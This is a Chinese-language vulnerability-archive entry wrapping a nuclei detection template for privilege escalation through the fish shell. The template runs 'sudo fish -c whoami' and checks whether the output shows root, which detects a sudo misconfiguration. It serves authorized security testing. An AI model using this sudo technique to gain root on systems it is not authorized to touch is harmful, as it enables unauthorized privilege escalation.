---
title: 'privesc-fish: fish - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: fish
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-fish.yaml
biupoc_url: https://poc.biu.life/ti/F0jD5tYuld6y5iib1NlCDOIrYqzKGif3PGe0xFJ1e9k5skOVlyRRLtmwgNnzv4btXMBMHAkwuxfpRu7ZQA
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-fish.yaml
- https://mygit.osfipin.com/release/139076779
- https://www.piwheels.org/logs/0000/1146/3624.txt
- https://gtfobins.org/
- https://viperone.gitbook.io/pentest-everything/writeups/to-do/fish
- https://medium.com/@johnniketas/proving-grounds-fish-686641bf1bdc
- https://medium.com/@dumbangrydog/pg-practice-fish-windows-1d014ad8aeab
---

# privesc-fish: fish - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/F0jD5tYuld6y5iib1NlCDOIrYqzKGif3PGe0xFJ1e9k5skOVlyRRLtmwgNnzv4btXMBMHAkwuxfpRu7ZQA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：fish
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fish is a user-friendly command-line shell for Unix-like operating systems. It provides features such as syntax highlighting, autosuggestions, and a built-in scripting language. Fish aims to be easy to use and learn, making it a popular choice for both interactive shell usage and scripting.

## PoC

```yaml
id: privesc-fish

info:
  name: fish - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    fish is a user-friendly command-line shell for Unix-like operating systems. It provides features such as syntax highlighting, autosuggestions, and a built-in scripting language. Fish aims to be easy to use and learn, making it a popular choice for both interactive shell usage and scripting.
  reference:
    - https://gtfobins.github.io/gtfobins/fish/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,fish,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      fish -c 'whoami'

  - engine:
      - sh
      - bash
    source: |
      sudo fish -c 'whoami'

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 4a0a0047304502205022eaaf352eb396f94084afb5f447ec41826e7546ee1768f0ccddd95a7f463e022100e9298ebeac5866aa6c3157ca4a363f35917b7f0be12078031245c5d87a38f4e2:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-fish-fish-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-fish-fish-privilege-escalation.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-fish.yaml
- https://mygit.osfipin.com/release/139076779
- https://www.piwheels.org/logs/0000/1146/3624.txt
- https://gtfobins.org/
- https://viperone.gitbook.io/pentest-everything/writeups/to-do/fish
- https://medium.com/@johnniketas/proving-grounds-fish-686641bf1bdc
- https://medium.com/@dumbangrydog/pg-practice-fish-windows-1d014ad8aeab
